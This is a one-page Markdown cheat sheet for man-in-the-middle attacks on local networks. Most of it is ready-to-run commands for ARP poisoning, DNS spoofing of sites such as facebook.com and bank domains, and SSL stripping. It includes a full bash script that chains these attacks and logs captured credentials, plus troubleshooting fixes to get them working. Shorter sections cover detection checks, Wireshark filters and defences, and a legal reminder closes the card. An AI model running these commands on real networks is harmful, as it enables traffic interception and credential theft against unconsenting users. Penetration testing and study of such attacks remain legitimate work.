# 🚀 MITM Quick Reference Card

One-page reference for common MITM attack scenarios and commands.

---

## ⚡ Pre-Attack Setup

```bash
# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Identify targets
nmap -sn 192.168.1.0/24
ip route | grep default

# Start packet capture
tcpdump -i eth0 -w capture.pcap &
```

---

## 🎯 Common Attack Scenarios

### Scenario 1: Basic ARP Spoofing
```bash
# Bidirectional ARP poisoning
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1

# Monitor traffic
tcpdump -i eth0 host 192.168.1.100
```

### Scenario 2: DNS Spoofing
```bash
# Create hosts file
echo "192.168.1.50 facebook.com *.facebook.com" > hosts.txt

# Start ARP + DNS spoofing
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &
dnsspoof -i eth0 -f hosts.txt
```

### Scenario 3: SSL Stripping
```bash
# Setup iptables
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# Start attacks
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &
sslstrip -l 8080 -w sslstrip.log
```

### Scenario 4: Complete MITM Chain
```bash
#!/bin/bash
TARGET="192.168.1.100"
GATEWAY="192.168.1.1"
IFACE="eth0"

# Enable forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Setup iptables
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# Start sslstrip
sslstrip -l 8080 -w /tmp/creds.log &

# Create DNS spoof hosts
echo "192.168.1.50 *.bank.com" > /tmp/hosts.txt

# Start attacks
arpspoof -i $IFACE -t $TARGET $GATEWAY &
arpspoof -i $IFACE -t $GATEWAY $TARGET &
dnsspoof -i $IFACE -f /tmp/hosts.txt &

# Monitor
tail -f /tmp/creds.log
```

---

## 🔧 Tool Cheat Sheet

### Ettercap
```bash
# GUI
ettercap -G

# Text mode ARP MITM
ettercap -T -q -i eth0 -M arp:remote /GATEWAY// /TARGET//

# With DNS plugin
ettercap -T -P dns_spoof -M arp /GATEWAY// /TARGET//
```

### Bettercap
```bash
# Interactive
sudo bettercap -iface eth0
> set arp.spoof.targets 192.168.1.100
> arp.spoof on
> net.sniff on

# One-liner
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.100; arp.spoof on; net.sniff on"
```

### mitmproxy
```bash
# Transparent mode
mitmproxy --mode transparent --showhost

# With script
mitmproxy -s script.py --mode transparent
```

---

## 🔍 Detection Quick Checks

### Check ARP Cache
```bash
# Linux
arp -n | grep GATEWAY_IP

# Look for multiple MACs
arp -n | sort -k1 | uniq -c | awk '$1 > 1'
```

### Verify DNS
```bash
# Compare DNS responses
dig @8.8.8.8 bank.com +short
dig @1.1.1.1 bank.com +short

# Check for local DNS responses
tcpdump -i eth0 'src port 53 and not src host 8.8.8.8'
```

### Check SSL/TLS
```bash
# Verify certificate
openssl s_client -connect bank.com:443 -showcerts

# Check HSTS
curl -I https://bank.com | grep -i strict-transport-security
```

---

## 🛡️ Quick Defense

### Static ARP Entry
```bash
# Linux
sudo arp -s 192.168.1.1 aa:bb:cc:dd:ee:ff

# Windows
arp -s 192.168.1.1 aa-bb-cc-dd-ee-ff
```

### Force DNS
```bash
# Use secure DNS
echo "nameserver 1.1.1.1" | sudo tee /etc/resolv.conf
echo "nameserver 8.8.8.8" | sudo tee -a /etc/resolv.conf

# DNS over HTTPS (Firefox)
about:config → network.trr.mode = 2
```

### VPN Protection
```bash
# Encrypt all traffic
openvpn --config client.ovpn
```

---

## 📊 Wireshark Filters

```
# ARP spoofing
arp.duplicate-address-detected
arp.isgratuitous

# DNS spoofing
dns.flags.response == 1 && ip.src != 8.8.8.8

# SSL stripping
http.request && tls.handshake.type == 1

# Credentials
http.request.method == "POST" && http.file_data contains "password"
```

---

## 🚨 Common Errors & Fixes

### "Cannot forward packets"
```bash
# Enable forwarding
sudo sysctl -w net.ipv4.ip_forward=1
cat /proc/sys/net/ipv4/ip_forward  # Should show 1
```

### "arpspoof not working"
```bash
# Check network connectivity
ping -c 1 192.168.1.1

# Verify interface is up
sudo ifconfig eth0 up

# Check permissions
sudo arpspoof -i eth0 -t TARGET GATEWAY
```

### "sslstrip not capturing"
```bash
# Verify iptables
sudo iptables -t nat -L -n -v

# Check if listening
netstat -tulpn | grep 8080

# Try different port
sslstrip -l 10000
```

### "DNS spoof not working"
```bash
# Check if ARP poisoning is active
arp -n | grep GATEWAY_IP

# Verify hosts file format
cat hosts.txt
# Should be: IP domain.com

# Try with specific domain
dnsspoof -i eth0 'host target.com'
```

---

## ⚠️ Legal Reminder

**Only use on:**
- ✅ Your own networks
- ✅ With written permission
- ✅ In authorized penetration tests
- ✅ Lab environments

**Never use on:**
- ❌ Public Wi-Fi
- ❌ Corporate networks without authorization
- ❌ Any network you don't own
- ❌ Production systems without approval

---

## 📚 More Information

Full guides available in repository:
- `ARP-Spoofing-Attacks.md`
- `DNS-Spoofing-Attacks.md`
- `SSL-Stripping-Attacks.md`
- `Tools-Frameworks.md`
- `Detection-Methods.md`

---

**Last Updated**: February 2026
